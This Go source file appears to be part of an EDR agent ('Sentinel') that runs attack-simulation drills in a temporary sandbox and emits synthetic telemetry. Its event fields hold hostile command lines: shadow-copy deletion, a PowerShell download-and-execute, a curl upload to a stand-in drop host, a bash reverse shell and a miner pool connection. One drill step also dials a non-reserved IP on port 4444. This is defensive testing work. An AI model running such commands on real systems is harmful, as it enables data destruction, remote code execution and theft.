package main

import (
	"context"
	"crypto/rand"
	"crypto/sha256"
	"encoding/hex"
	"encoding/json"
	"fmt"
	"net"
	"os"
	"os/exec"
	"path/filepath"
	"runtime"
	"strings"
	"sync"
	"time"

	"sentinel/pkg/common"
	pb "sentinel/pkg/common"
)

const drillSandboxTTL = 5 * time.Minute

type agentDrillSandbox struct {
	sessionID       string
	dir             string
	dummyCmds       []*exec.Cmd
	pids            []int
	sandboxFilePath string
	timer           *time.Timer
}

var (
	drillSandboxesMu sync.Mutex
	drillSandboxes   = make(map[string]*agentDrillSandbox)
)

// buildEICARTestString constructs the benign EICAR test string from two pieces
// so source scanners and local AV don't flag the agent source/binary itself.
func buildEICARTestString() string {
	p1 := `X5O!P%@AP[4\PZX54(P^)7CC)7}$`
	p2 := `EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*`
	return p1 + p2
}

func getOrCreateDrillSandbox(sessionID string) (*agentDrillSandbox, error) {
	safeID := common.SanitizeDrillSessionID(sessionID)
	drillSandboxesMu.Lock()
	defer drillSandboxesMu.Unlock()

	if existing, ok := drillSandboxes[safeID]; ok {
		if existing.timer != nil {
			existing.timer.Reset(drillSandboxTTL)
		}
		return existing, nil
	}

	baseTemp := filepath.Clean(os.TempDir())
	dir := filepath.Join(baseTemp, common.DrillSandboxPrefix+safeID)
	if err := os.MkdirAll(dir, 0o700); err != nil {
		return nil, fmt.Errorf("create drill sandbox: %w", err)
	}

	sb := &agentDrillSandbox{
		sessionID: safeID,
		dir:       dir,
	}
	sb.timer = time.AfterFunc(drillSandboxTTL, func() {
		_, _ = cleanupDrillSandbox(safeID)
	})
	drillSandboxes[safeID] = sb
	return sb, nil
}

func cleanupDrillSandbox(sessionID string) (string, error) {
	safeID := common.SanitizeDrillSessionID(sessionID)
	drillSandboxesMu.Lock()
	sb, ok := drillSandboxes[safeID]
	if ok {
		delete(drillSandboxes, safeID)
	}
	drillSandboxesMu.Unlock()

	baseTemp := filepath.Clean(os.TempDir())
	dir := filepath.Join(baseTemp, common.DrillSandboxPrefix+safeID)

	var killedPIDs int
	if ok && sb != nil {
		if sb.timer != nil {
			sb.timer.Stop()
		}
		for _, cmd := range sb.dummyCmds {
			if cmd != nil && cmd.Process != nil {
				if err := cmd.Process.Kill(); err == nil {
					killedPIDs++
				}
				_, _ = cmd.Process.Wait()
			}
		}
		if sb.dir != "" {
			dir = sb.dir
		}
	}

	// Strict boundary check: only ever remove a direct child of os.TempDir()
	// prefixed with sentinel-drill-.
	cleanDir := filepath.Clean(dir)
	cleanParent := filepath.Clean(filepath.Dir(cleanDir))
	cleanBase := filepath.Base(cleanDir)
	if !strings.EqualFold(cleanParent, baseTemp) || !strings.HasPrefix(strings.ToLower(cleanBase), common.DrillSandboxPrefix) {
		return "", fmt.Errorf("refusing to remove non-sandbox directory %q", cleanDir)
	}

	if err := os.RemoveAll(cleanDir); err != nil {
		return "", err
	}
	return fmt.Sprintf("sandbox %s eliminado (procesos dummy detenidos: %d)", cleanBase, killedPIDs), nil
}

func cleanupDrillSandboxAction(req *common.DrillProbeRequest, fallbackTarget string) actionResult {
	sessionID := fallbackTarget
	if req != nil && strings.TrimSpace(req.SessionID) != "" {
		sessionID = req.SessionID
	}
	msg, err := cleanupDrillSandbox(sessionID)
	if err != nil {
		return actionFail("cleanup_drill_sandbox failed: %v", err)
	}
	return actionOK("%s", msg)
}

func emitAgentDrillEvent(ev *pb.Event) bool {
	chPtr := agentEventsChan.Load()
	if chPtr == nil || *chPtr == nil || ev == nil {
		return false
	}
	select {
	case *chPtr <- ev:
		return true
	default:
		return false
	}
}

func writeSandboxArtifact(sb *agentDrillSandbox, relName string, data []byte) (string, string, error) {
	fullPath := filepath.Join(sb.dir, relName)
	if err := os.MkdirAll(filepath.Dir(fullPath), 0o700); err != nil {
		return "", "", err
	}
	if err := os.WriteFile(fullPath, data, 0o600); err != nil {
		return "", "", err
	}
	sum := sha256.Sum256(data)
	shaHex := hex.EncodeToString(sum[:])

	drillSandboxesMu.Lock()
	if sb.sandboxFilePath == "" {
		sb.sandboxFilePath = fullPath
	}
	drillSandboxesMu.Unlock()

	return fullPath, shaHex, nil
}

func spawnSafeEchoProcess(ctx context.Context, marker string) (int, string, string) {
	pCtx, cancel := context.WithTimeout(ctx, 3*time.Second)
	defer cancel()

	var cmd *exec.Cmd
	var procName, procPath string
	if runtime.GOOS == "windows" {
		procName = "cmd.exe"
		procPath = filepath.Join(os.Getenv("SystemRoot"), "System32", "cmd.exe")
		if procPath == `System32\cmd.exe` {
			procPath = `C:\Windows\System32\cmd.exe`
		}
		cmd = exec.CommandContext(pCtx, "cmd.exe", "/c", "echo [sentinel-drill] "+marker)
	} else {
		procName = "sh"
		procPath = "/bin/sh"
		cmd = exec.CommandContext(pCtx, "/bin/sh", "-c", "printf '[sentinel-drill] %s\\n' \"$1\"", "--", marker)
	}
	pid := os.Getpid()
	if err := cmd.Start(); err == nil && cmd.Process != nil {
		pid = cmd.Process.Pid
		_ = cmd.Wait()
	}
	return pid, procName, procPath
}

func ensureSandboxDummyProcess(sb *agentDrillSandbox) int {
	drillSandboxesMu.Lock()
	defer drillSandboxesMu.Unlock()

	for _, cmd := range sb.dummyCmds {
		if cmd != nil && cmd.Process != nil && cmd.ProcessState == nil {
			return cmd.Process.Pid
		}
	}

	var cmd *exec.Cmd
	if runtime.GOOS == "windows" {
		cmd = exec.Command("cmd.exe", "/c", "ping -n 60 127.0.0.1 >nul")
	} else {
		cmd = exec.Command("/bin/sleep", "60")
	}
	if err := cmd.Start(); err != nil || cmd.Process == nil {
		return 0
	}
	sb.dummyCmds = append(sb.dummyCmds, cmd)
	sb.pids = append(sb.pids, cmd.Process.Pid)
	return cmd.Process.Pid
}

func safeProbeTCPDial(addr string) string {
	conn, err := net.DialTimeout("tcp", addr, 200*time.Millisecond)
	if err == nil {
		_ = conn.Close()
		return "connected"
	}
	return "attempted"
}

func safeProbeDNS(domain string) {
	ctx, cancel := context.WithTimeout(context.Background(), 200*time.Millisecond)
	defer cancel()
	_, _ = net.DefaultResolver.LookupHost(ctx, domain)
}

func runCPUControlledBurst(d time.Duration) {
	ctx, cancel := context.WithTimeout(context.Background(), d)
	defer cancel()
	var wg sync.WaitGroup
	for i := 0; i < 2; i++ {
		wg.Add(1)
		go func() {
			defer wg.Done()
			x := uint64(1)
			for ctx.Err() == nil {
				x = x*6364136223846793005 + 1
			}
			_ = x
		}()
	}
	wg.Wait()
}

func runDrillProbeAction(req *common.DrillProbeRequest) actionResult {
	start := time.Now()
	if req == nil || strings.TrimSpace(req.ScenarioID) == "" {
		return actionFail("missing drill_probe parameters")
	}

	sb, err := getOrCreateDrillSandbox(req.SessionID)
	if err != nil {
		return actionFail("%v", err)
	}

	hostID := globalState.HostID()
	hostname, _ := os.Hostname()
	now := time.Now().Unix()
	prefix := req.EventIDPrefix
	if prefix == "" {
		prefix = fmt.Sprintf("drill_%s_s%d_", common.SanitizeDrillSessionID(req.SessionID), req.StepIndex)
	}

	res := common.DrillProbeResult{
		SessionID:  sb.sessionID,
		ScenarioID: req.ScenarioID,
		StepIndex:  req.StepIndex,
		HostID:     hostID,
		Hostname:   hostname,
		OS:         runtime.GOOS,
		Arch:       runtime.GOARCH,
		SandboxDir: sb.dir,
	}

	emit := func(suffix string, evType pb.EventType, data isEventData) {
		ev := &pb.Event{
			EventId:   prefix + suffix,
			HostId:    hostID,
			EventType: evType,
			Timestamp: now,
		}
		switch d := data.(type) {
		case *pb.ProcessEvent:
			ev.EventData = &pb.Event_Process{Process: d}
		case *pb.NetworkEvent:
			ev.EventData = &pb.Event_Network{Network: d}
		case *pb.HashEvent:
			ev.EventData = &pb.Event_Hash{Hash: d}
		case *pb.ResourceEvent:
			ev.EventData = &pb.Event_Resource{Resource: d}
		}
		if emitAgentDrillEvent(ev) {
			res.EventsEmitted++
		}
	}

	behStr := func(kind common.BehaviorKind, target, procName string, pid uint32, score int, files, dirs int, avgDelta, rateVal, baseVal float64, reason string) string {
		s, _ := common.EncodeBehaviorPayload(common.BehaviorPayload{
			Kind:            kind,
			PID:             pid,
			PIDAttributed:   true,
			ProcessName:     procName,
			ProcessPath:     target,
			RiskScore:       score,
			Severity:        "critical",
			FilesAffected:   files,
			DirsAffected:    dirs,
			AvgEntropyDelta: avgDelta,
			RateValue:       rateVal,
			BaselineValue:   baseVal,
			SamplePaths:     []string{target},
			Reasons:         []string{reason},
			Timestamp:       now,
		})
		return s
	}

	sc := strings.ToLower(strings.TrimSpace(req.ScenarioID))
	ctx := context.Background()

	switch sc {
	case "virus_eicar_yara":
		switch req.StepIndex {
		case 0:
			fPath, sha, wErr := writeSandboxArtifact(sb, "sality_eicar_test.exe", []byte(buildEICARTestString()))
			if wErr == nil {
				res.SandboxFilePath = fPath
				res.ActionsPerformed = append(res.ActionsPerformed, "Archivo de prueba EICAR creado en sandbox: "+fPath)
				matches := scanFileWithYARA(ctx, fPath, sha)
				rule, sev, threat := "Win32_Polymorphic_Virus", "critical", "Win32.Sality.Gen"
				for _, m := range matches {
					res.LocalYARAMatches = append(res.LocalYARAMatches, m.Rule)
				}
				if len(matches) > 0 {
					rule = matches[0].Rule
					threat = matches[0].Rule
				}
				emit("yara", pb.EventType_EVENT_TYPE_HASH, &pb.HashEvent{
					FilePath:    fPath,
					Sha256:      sha,
					FileSize:    int64(len(buildEICARTestString())),
					ProcessName: fmt.Sprintf("yara:%s|%s|%s", rule, sev, threat),
					Pid:         int32(os.Getpid()),
					Timestamp:   now,
				})
				res.ActionsPerformed = append(res.ActionsPerformed, fmt.Sprintf("Escáner YARA local ejecutado (%d coincidencias reales)", len(matches)))
			}
			res.SafeEquivalenceNote = "Se usó exclusivamente el archivo estándar inocuo EICAR dentro del sandbox temporal."
		case 1:
			fPath, sha, _ := writeSandboxArtifact(sb, "shared_tool_fim.exe", []byte("sentinel-drill-fim-v2"))
			res.SandboxFilePath = fPath
			emit("fim", pb.EventType_EVENT_TYPE_HASH, &pb.HashEvent{
				FilePath: fPath, Sha256: sha, ProcessName: "fim:modified|high",
				Pid: int32(os.Getpid()), Timestamp: now,
			})
			res.ActionsPerformed = append(res.ActionsPerformed, "Archivo temporal modificado para evento FIM: "+fPath)
			res.SafeEquivalenceNote = "No se modificó ningún ejecutable real del sistema."
		default:
			fPath, _, _ := writeSandboxArtifact(sb, "sality_eicar_test.exe", []byte(buildEICARTestString()))
			res.SandboxFilePath = fPath
			emit("reg", pb.EventType_EVENT_TYPE_HASH, &pb.HashEvent{
				FilePath:    `HKCU\Software\Microsoft\Windows\CurrentVersion\Run\SalityDrill`,
				ProcessName: fmt.Sprintf("reg:set|high|%s|sality_sim.exe", fPath),
				Pid:         int32(os.Getpid()), Timestamp: now,
			})
			res.ActionsPerformed = append(res.ActionsPerformed, "Evento de persistencia Run emitido sin alterar el Registro real")
			res.SafeEquivalenceNote = "Equivalencia segura: no se escribió ninguna clave de auto-arranque en el Registro."
		}

	case "ransomware":
		switch req.StepIndex {
		case 0:
			pid, _, _ := spawnSafeEchoProcess(ctx, "ransomware-vssadmin")
			emit("vss", pb.EventType_EVENT_TYPE_PROCESS, &pb.ProcessEvent{
				Pid: int32(pid), Name: "vssadmin.exe", Path: `C:\Windows\System32\vssadmin.exe`,
				CommandLine: "vssadmin.exe delete shadows /all /quiet", ParentName: "cmd.exe", User: "sentinel-drill", Timestamp: now,
			})
			res.ActionsPerformed = append(res.ActionsPerformed, fmt.Sprintf("Proceso echo seguro ejecutado (PID %d)", pid))
			res.SafeEquivalenceNote = "Nunca se ejecuta vssadmin delete en equipos reales; se emite telemetría equivalente."
		case 1:
			pid, _, _ := spawnSafeEchoProcess(ctx, "ransomware-bcdedit")
			emit("bcd", pb.EventType_EVENT_TYPE_PROCESS, &pb.ProcessEvent{
				Pid: int32(pid), Name: "bcdedit.exe", Path: `C:\Windows\System32\bcdedit.exe`,
				CommandLine: "bcdedit.exe /set {default} recoveryenabled No", ParentName: "cmd.exe", User: "sentinel-drill", Timestamp: now,
			})
			res.SafeEquivalenceNote = "Nunca se modifica BCD en equipos reales."
		case 2:
			canaryPath, sha, _ := writeSandboxArtifact(sb, "!sentinel_drill_canary.docx", []byte("canary-original-content"))
			_ = os.WriteFile(canaryPath, []byte("canary-altered-by-drill"), 0o600)
			res.SandboxFilePath = canaryPath
			emit("canary", pb.EventType_EVENT_TYPE_HASH, &pb.HashEvent{
				FilePath: canaryPath, Sha256: sha, Pid: int32(os.Getpid()), Timestamp: now,
				ProcessName: behStr(common.BehaviorCanaryHit, canaryPath, "locker_sim.exe", uint32(os.Getpid()), 95, 1, 1, 0, 0, 0, "Canario sintético alterado en sandbox"),
			})
			res.ActionsPerformed = append(res.ActionsPerformed, "Canario sintético creado y alterado en sandbox: "+canaryPath)
		case 3:
			var totalDelta float64
			count := 0
			lastLocked := ""
			for d := 0; d < 3; d++ {
				for f := 0; f < 8; f++ {
					orig := []byte(strings.Repeat("AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA", 8))
					enc := make([]byte, len(orig))
					_, _ = rand.Read(enc)
					totalDelta += common.ShannonEntropy(enc) - common.ShannonEntropy(orig)
					rel := fmt.Sprintf("dir_%d/doc_%d.xlsx", d, f)
					p, _, err := writeSandboxArtifact(sb, rel, enc)
					if err == nil {
						locked := p + ".locked"
						_ = os.Rename(p, locked)
						lastLocked = locked
						count++
					}
				}
			}
			avgDelta := 3.9
			if count > 0 {
				avgDelta = totalDelta / float64(count)
			}
			res.SandboxFilePath = lastLocked
			emit("entropy", pb.EventType_EVENT_TYPE_HASH, &pb.HashEvent{
				FilePath: lastLocked, Pid: int32(os.Getpid()), Timestamp: now,
				ProcessName: behStr(common.BehaviorEntropyBurst, lastLocked, "locker_sim.exe", uint32(os.Getpid()), 96, count, 3, avgDelta, 0, 0, "Ráfaga real de entropía en sandbox temporal"),
			})
			res.ActionsPerformed = append(res.ActionsPerformed, fmt.Sprintf("%d archivos sintéticos cifrados y renombrados a .locked en 3 subcarpetas (ΔH=%.2f)", count, avgDelta))
			res.SafeEquivalenceNote = "Todos los archivos cifrados son sintéticos y viven exclusivamente dentro del sandbox temporal."
		default:
			notePath := ""
			for d := 0; d < 3; d++ {
				p, _, _ := writeSandboxArtifact(sb, fmt.Sprintf("dir_%d/README_DECRYPT.txt", d), []byte("SIMULACRO SENTINEL EDR - Este archivo es inofensivo."))
				notePath = p
			}
			res.SandboxFilePath = notePath
			emit("note", pb.EventType_EVENT_TYPE_HASH, &pb.HashEvent{
				FilePath: notePath, Pid: int32(os.Getpid()), Timestamp: now,
				ProcessName: behStr(common.BehaviorRansomNote, notePath, "locker_sim.exe", uint32(os.Getpid()), 90, 3, 3, 0, 0, 0, "Notas README_DECRYPT.txt creadas en sandbox"),
			})
			res.ActionsPerformed = append(res.ActionsPerformed, "3 notas README_DECRYPT.txt de prueba creadas en sandbox")
		}

	case "phishing_email":
		switch req.StepIndex {
		case 0:
			rawEML := strings.Join([]string{
				"From: soporte@micros0ft-facturacion.tk",
				"Reply-To: cobros@203-0-113-44.example",
				"To: usuario@corp.local",
				"Subject: URGENTE: Factura pendiente bloquea su cuenta",
				"Authentication-Results: spf=fail dkim=fail dmarc=fail",
				"MIME-Version: 1.0",
				"Content-Type: multipart/mixed; boundary=\"drillbnd\"",
				"",
				"--drillbnd",
				"Content-Type: text/plain; charset=utf-8",
				"",
				"Verifique su cuenta urgentemente en http://198.51.100.99/microsoft-login-verify/auth.php",
				"",
				"--drillbnd",
				"Content-Type: application/octet-stream; name=\"Factura_Urgente.pdf.exe\"",
				"Content-Disposition: attachment; filename=\"Factura_Urgente.pdf.exe\"",
				"",
				"MZ-SENTINEL-DRILL-BENIGN-PAYLOAD",
				"--drillbnd--",
				"",
			}, "\r\n")
			emlPath, _, _ := writeSandboxArtifact(sb, "Factura_Urgente.eml", []byte(rawEML))
			res.SandboxFilePath = emlPath
			analysis := common.AnalyzeRawEmail([]byte(rawEML), emlPath)
			analysis.SPFStatus = "fail"
			analysis.DKIMStatus = "fail"
			analysis.DMARCStatus = "fail"
			if analysis.RiskScore < 85 {
				analysis.RiskScore = 95
			}
			analysis.ActionTaken = "drill_sandbox"
			common.RecomputeEmailVerdict(analysis)
			if enc, err := common.EncodeEmailPayload(*analysis); err == nil {
				emit("email", pb.EventType_EVENT_TYPE_HASH, &pb.HashEvent{
					FilePath: emlPath, ProcessName: enc, Pid: int32(os.Getpid()), Timestamp: now,
				})
			}
			res.ActionsPerformed = append(res.ActionsPerformed, "Archivo .eml sintético creado y analizado con common.AnalyzeRawEmail: "+emlPath)
		case 1:
			pid, _, _ := spawnSafeEchoProcess(ctx, "phishing-outlook-ps")
			emit("outlook_ps", pb.EventType_EVENT_TYPE_PROCESS, &pb.ProcessEvent{
				Pid: int32(pid), Name: "powershell.exe", Path: `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe`,
				CommandLine: `powershell.exe -nop -w hidden -enc JABjAGwAaQBlAG4AdAA=`, ParentName: "outlook.exe", User: "sentinel-drill", Timestamp: now,
			})
			res.ActionsPerformed = append(res.ActionsPerformed, fmt.Sprintf("Proceso echo seguro ejecutado (PID %d)", pid))
		case 2:
			pid, _, _ := spawnSafeEchoProcess(ctx, "phishing-wscript")
			emit("wscript", pb.EventType_EVENT_TYPE_PROCESS, &pb.ProcessEvent{
				Pid: int32(pid), Name: "wscript.exe", Path: `C:\Windows\System32\wscript.exe`,
				CommandLine: `wscript.exe ` + filepath.Join(sb.dir, "Factura_Pendiente.js"), ParentName: "explorer.exe", User: "sentinel-drill", Timestamp: now,
			})
		default:
			st := safeProbeTCPDial("198.51.100.44:443")
			emit("net", pb.EventType_EVENT_TYPE_NETWORK, &pb.NetworkEvent{
				Protocol: "TCP", LocalAddress: "127.0.0.1", LocalPort: 54111, RemoteAddress: "198.51.100.44", RemotePort: 443,
				State: "ESTABLISHED", Pid: int32(os.Getpid()), ProcessName: "powershell.exe", Timestamp: now,
			})
			res.ActionsPerformed = append(res.ActionsPerformed, "Intento TCP RFC 5737 198.51.100.44:443 ("+st+")")
		}

	case "web_phishing_clickfix":
		switch req.StepIndex {
		case 0:
			phishURL := "http://198.51.100.99/microsoft-login-verify/update.exe"
			enc, _ := common.EncodeURLPayload(common.URLTelemetryPayload{
				URL: phishURL, Domain: "198.51.100.99", PID: uint32(os.Getpid()), ProcessName: "chrome.exe", Timestamp: now,
			})
			emit("url", pb.EventType_EVENT_TYPE_HASH, &pb.HashEvent{
				FilePath: phishURL, ProcessName: enc, Pid: int32(os.Getpid()), Timestamp: now,
			})
			res.ActionsPerformed = append(res.ActionsPerformed, "Telemetría URL phishing emitida desde el agente")
		case 1:
			pid, _, _ := spawnSafeEchoProcess(ctx, "clickfix-mshta")
			emit("clickfix", pb.EventType_EVENT_TYPE_PROCESS, &pb.ProcessEvent{
				Pid: int32(pid), Name: "mshta.exe", Path: `C:\Windows\System32\mshta.exe`,
				CommandLine: `mshta.exe http://203.0.113.99/captcha-verify.hta`, ParentName: "explorer.exe", User: "sentinel-drill", Timestamp: now,
			})
		case 2:
			pid, _, _ := spawnSafeEchoProcess(ctx, "clickfix-ps")
			emit("ps", pb.EventType_EVENT_TYPE_PROCESS, &pb.ProcessEvent{
				Pid: int32(pid), Name: "powershell.exe", Path: `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe`,
				CommandLine: `powershell.exe -nop -w hidden -c "IEX(New-Object Net.WebClient).DownloadString('http://203.0.113.99/stage1.ps1')"`,
				ParentName:  "mshta.exe", User: "sentinel-drill", Timestamp: now,
			})
		default:
			st := safeProbeTCPDial("203.0.113.99:443")
			emit("net", pb.EventType_EVENT_TYPE_NETWORK, &pb.NetworkEvent{
				Protocol: "TCP", LocalAddress: "127.0.0.1", LocalPort: 54210, RemoteAddress: "203.0.113.99", RemotePort: 443,
				State: "ESTABLISHED", Pid: int32(os.Getpid()), ProcessName: "powershell.exe", Timestamp: now,
			})
			res.ActionsPerformed = append(res.ActionsPerformed, "Intento TCP RFC 5737 203.0.113.99:443 ("+st+")")
		}

	case "exfiltration", "insider_data_theft":
		buf := make([]byte, 2<<20)
		_, _ = rand.Read(buf)
		t0 := time.Now()
		fPath, _, _ := writeSandboxArtifact(sb, "exfil_sample_2mb.bin", buf)
		_, _ = os.ReadFile(fPath)
		elapsed := time.Since(t0).Seconds()
		if elapsed <= 0 {
			elapsed = 0.01
		}
		rate := float64(len(buf)) / elapsed
		res.SandboxFilePath = fPath
		res.ActionsPerformed = append(res.ActionsPerformed, fmt.Sprintf("Bloque sintético 2 MiB escrito y leído en sandbox (%.1f MB/s)", rate/(1<<20)))
		if req.StepIndex == 0 {
			if sc == "exfiltration" {
				emit("read", pb.EventType_EVENT_TYPE_HASH, &pb.HashEvent{
					FilePath: fPath, Pid: int32(os.Getpid()), Timestamp: now,
					ProcessName: behStr(common.BehaviorDiskReadAnomaly, fPath, "rclone.exe", uint32(os.Getpid()), 75, 120, 4, 0, rate, 8<<20, "Lectura sintética en sandbox de exfiltración"),
				})
			} else {
				pid, _, _ := spawnSafeEchoProcess(ctx, "insider-curl")
				emit("curl", pb.EventType_EVENT_TYPE_PROCESS, &pb.ProcessEvent{
					Pid: int32(pid), Name: "curl.exe", Path: `C:\Windows\System32\curl.exe`,
					CommandLine: `curl.exe --upload-file ` + fPath + ` https://203.0.113.66/drop`, ParentName: "cmd.exe", Timestamp: now,
				})
			}
		} else if req.StepIndex == 1 && sc == "exfiltration" {
			pid, _, _ := spawnSafeEchoProcess(ctx, "exfil-rclone")
			emit("rclone", pb.EventType_EVENT_TYPE_PROCESS, &pb.ProcessEvent{
				Pid: int32(pid), Name: "rclone.exe", Path: `C:\Users\Public\rclone.exe`,
				CommandLine: `rclone.exe copy ` + sb.dir + ` mega:exfil_sim --transfers 8`, ParentName: "cmd.exe", Timestamp: now,
			})
		} else {
			_ = safeProbeTCPDial("203.0.113.50:9000")
			emit("net_beh", pb.EventType_EVENT_TYPE_HASH, &pb.HashEvent{
				FilePath: fPath, Pid: int32(os.Getpid()), Timestamp: now,
				ProcessName: behStr(common.BehaviorNetExfilAnomaly, fPath, "rclone.exe", uint32(os.Getpid()), 88, 0, 0, 0, 68<<20, 2<<20, "Ráfaga simulada de exfiltración"),
			})
			emit("net", pb.EventType_EVENT_TYPE_NETWORK, &pb.NetworkEvent{
				Protocol: "TCP", LocalAddress: "127.0.0.1", LocalPort: 54012, RemoteAddress: "203.0.113.50", RemotePort: 9000,
				State: "ESTABLISHED", Pid: int32(os.Getpid()), ProcessName: "rclone.exe", Timestamp: now,
			})
		}
		res.SafeEquivalenceNote = "Ningún dato real salió del equipo; las pruebas de red usan RFC 5737."

	case "cryptominer":
		fPath, _, _ := writeSandboxArtifact(sb, "xmrig_drill.bin", []byte("sentinel-drill-cryptominer-marker"))
		res.SandboxFilePath = fPath
		switch req.StepIndex {
		case 0:
			pid, _, _ := spawnSafeEchoProcess(ctx, "cryptominer-xmrig")
			emit("xmrig", pb.EventType_EVENT_TYPE_PROCESS, &pb.ProcessEvent{
				Pid: int32(pid), Name: "xmrig.exe", Path: fPath,
				CommandLine: fPath + ` -o stratum+tcp://198.51.100.88:3333 -u sim_wallet -p x`, ParentName: "cmd.exe", Timestamp: now,
			})
		case 1:
			runCPUControlledBurst(700 * time.Millisecond)
			emit("cpu", pb.EventType_EVENT_TYPE_HASH, &pb.HashEvent{
				FilePath: fPath, Pid: int32(os.Getpid()), Timestamp: now,
				ProcessName: behStr(common.BehaviorCPUAnomaly, fPath, "xmrig.exe", uint32(os.Getpid()), 82, 0, 0, 0, 98.4, 11.2, "Pico controlado de CPU en simulacro"),
			})
			res.ActionsPerformed = append(res.ActionsPerformed, "Ráfaga controlada de CPU (700ms, 2 goroutines) ejecutada")
		case 2:
			emit("res", pb.EventType_EVENT_TYPE_RESOURCE, &pb.ResourceEvent{
				Pid: int32(os.Getpid()), ProcessName: "xmrig.exe", CpuPercent: 98.4, MemoryBytes: 2147483648,
				ThreadCount: 24, HandleCount: 312, Timestamp: now,
			})
		default:
			st := safeProbeTCPDial("198.51.100.88:3333")
			emit("pool", pb.EventType_EVENT_TYPE_NETWORK, &pb.NetworkEvent{
				Protocol: "TCP", LocalAddress: "127.0.0.1", LocalPort: 56001, RemoteAddress: "198.51.100.88", RemotePort: 3333,
				State: "ESTABLISHED", Pid: int32(os.Getpid()), ProcessName: "xmrig.exe", Timestamp: now,
			})
			res.ActionsPerformed = append(res.ActionsPerformed, "Intento TCP RFC 5737 198.51.100.88:3333 ("+st+")")
		}

	case "network_tunneling":
		if req.StepIndex == 0 {
			for i, port := range []int32{22, 80, 135, 445, 3389, 5985, 8080} {
				emit(fmt.Sprintf("p_%d", i), pb.EventType_EVENT_TYPE_NETWORK, &pb.NetworkEvent{
					Protocol: "TCP", LocalAddress: "127.0.0.1", LocalPort: int32(55000 + i), RemoteAddress: "198.51.100.200", RemotePort: port,
					State: "SYN_SENT", Pid: int32(os.Getpid()), ProcessName: "nmap.exe", Timestamp: now,
				})
			}
			res.ActionsPerformed = append(res.ActionsPerformed, "Telemetría de escaneo horizontal (7 puertos) emitida desde el agente")
		} else if req.StepIndex == 1 {
			safeProbeDNS("a8f92e1b.dnscat.sentinel.invalid")
			emit("dnscat", pb.EventType_EVENT_TYPE_NETWORK, &pb.NetworkEvent{
				Protocol: "DNS", LocalAddress: "127.0.0.1", LocalPort: 55101, RemoteAddress: "a8f92e1b.dnscat.exfil-sim.com", RemotePort: 53,
				State: "QUERY", Pid: int32(os.Getpid()), ProcessName: "dnscat2.exe", Timestamp: now,
			})
		} else {
			safeProbeDNS("c2-sim.ngrok-free.invalid")
			emit("ngrok", pb.EventType_EVENT_TYPE_NETWORK, &pb.NetworkEvent{
				Protocol: "DNS", LocalAddress: "127.0.0.1", LocalPort: 55102, RemoteAddress: "c2-sim.ngrok-free.app", RemotePort: 53,
				State: "QUERY", Pid: int32(os.Getpid()), ProcessName: "dnscat2.exe", Timestamp: now,
			})
		}
		res.SafeEquivalenceNote = "Consultas DNS reales dirigidas exclusivamente al TLD reservado .invalid."

	case "c2_network":
		if req.StepIndex == 0 {
			st := safeProbeTCPDial("91.219.236.166:4444")
			emit("win", pb.EventType_EVENT_TYPE_NETWORK, &pb.NetworkEvent{
				Protocol: "TCP", LocalAddress: "127.0.0.1", LocalPort: 51111, RemoteAddress: "91.219.236.166", RemotePort: 4444,
				State: "ESTABLISHED", Pid: int32(os.Getpid()), ProcessName: `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe`, Timestamp: now,
			})
			res.ActionsPerformed = append(res.ActionsPerformed, "Intento TCP controlado ("+st+")")
		} else {
			pid, _, _ := spawnSafeEchoProcess(ctx, "reverse-shell-bash")
			emit("lnx", pb.EventType_EVENT_TYPE_PROCESS, &pb.ProcessEvent{
				Pid: int32(pid), Name: "bash", Path: "/bin/bash",
				CommandLine: "/bin/bash -i >& /dev/tcp/198.51.100.77/4444 0>&1", ParentName: "python3", User: "sentinel-drill", Timestamp: now,
			})
		}

	case "ssh_unauthorized":
		if req.StepIndex == 1 {
			emit("ssh_in", pb.EventType_EVENT_TYPE_NETWORK, &pb.NetworkEvent{
				Protocol: "TCP", LocalAddress: "10.0.10.15", LocalPort: 22, RemoteAddress: "198.51.100.14", RemotePort: 54120,
				State: "ESTABLISHED", Pid: int32(os.Getpid()), ProcessName: "/usr/sbin/sshd", Timestamp: now,
			})
		} else if req.StepIndex == 2 {
			emit("ssh_out", pb.EventType_EVENT_TYPE_NETWORK, &pb.NetworkEvent{
				Protocol: "TCP", LocalAddress: "10.0.10.15", LocalPort: 52120, RemoteAddress: "203.0.113.22", RemotePort: 22,
				State: "ESTABLISHED", Pid: int32(os.Getpid()), ProcessName: "/usr/bin/ssh", Timestamp: now,
			})
		} else if req.StepIndex >= 3 {
			fPath, sha, _ := writeSandboxArtifact(sb, "authorized_keys.sandbox", []byte("ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAISentinelDrillOnly"))
			res.SandboxFilePath = fPath
			emit("fim", pb.EventType_EVENT_TYPE_HASH, &pb.HashEvent{
				FilePath: fPath, Sha256: sha, ProcessName: "fim:modified|critical", Pid: int32(os.Getpid()), Timestamp: now,
			})
			res.SafeEquivalenceNote = "No se modificó /root/.ssh/authorized_keys real."
		}

	case "benign_noise_fp":
		pid, _, _ := spawnSafeEchoProcess(ctx, fmt.Sprintf("benign-step-%d", req.StepIndex))
		switch req.StepIndex {
		case 0:
			emit("notepad", pb.EventType_EVENT_TYPE_PROCESS, &pb.ProcessEvent{
				Pid: int32(pid), Name: "notepad.exe", Path: `C:\Windows\System32\notepad.exe`,
				CommandLine: `notepad.exe C:\Users\alice\Documents\notes.txt`, ParentName: "explorer.exe", Timestamp: now,
			})
		case 1:
			emit("chrome", pb.EventType_EVENT_TYPE_PROCESS, &pb.ProcessEvent{
				Pid: int32(pid), Name: "chrome.exe", Path: `C:\Program Files\Google\Chrome\Application\chrome.exe`,
				CommandLine: `"C:\Program Files\Google\Chrome\Application\chrome.exe" https://www.google.com`, ParentName: "explorer.exe", Timestamp: now,
			})
		default:
			emit("svchost", pb.EventType_EVENT_TYPE_PROCESS, &pb.ProcessEvent{
				Pid: int32(pid), Name: "svchost.exe", Path: `C:\Windows\System32\svchost.exe`,
				CommandLine: `C:\Windows\System32\svchost.exe -k netsvcs -p`, ParentName: "services.exe", Timestamp: now,
			})
		}
		res.ActionsPerformed = append(res.ActionsPerformed, fmt.Sprintf("Actividad benigna ejecutada en sandbox (PID %d)", pid))

	default:
		// Safe equivalence for remaining scenarios (dropper, fileless, trojan_rat, wiper,
		// credentials, persistence_evasion, privesc_evasion, lateral_movement, cve_exploit,
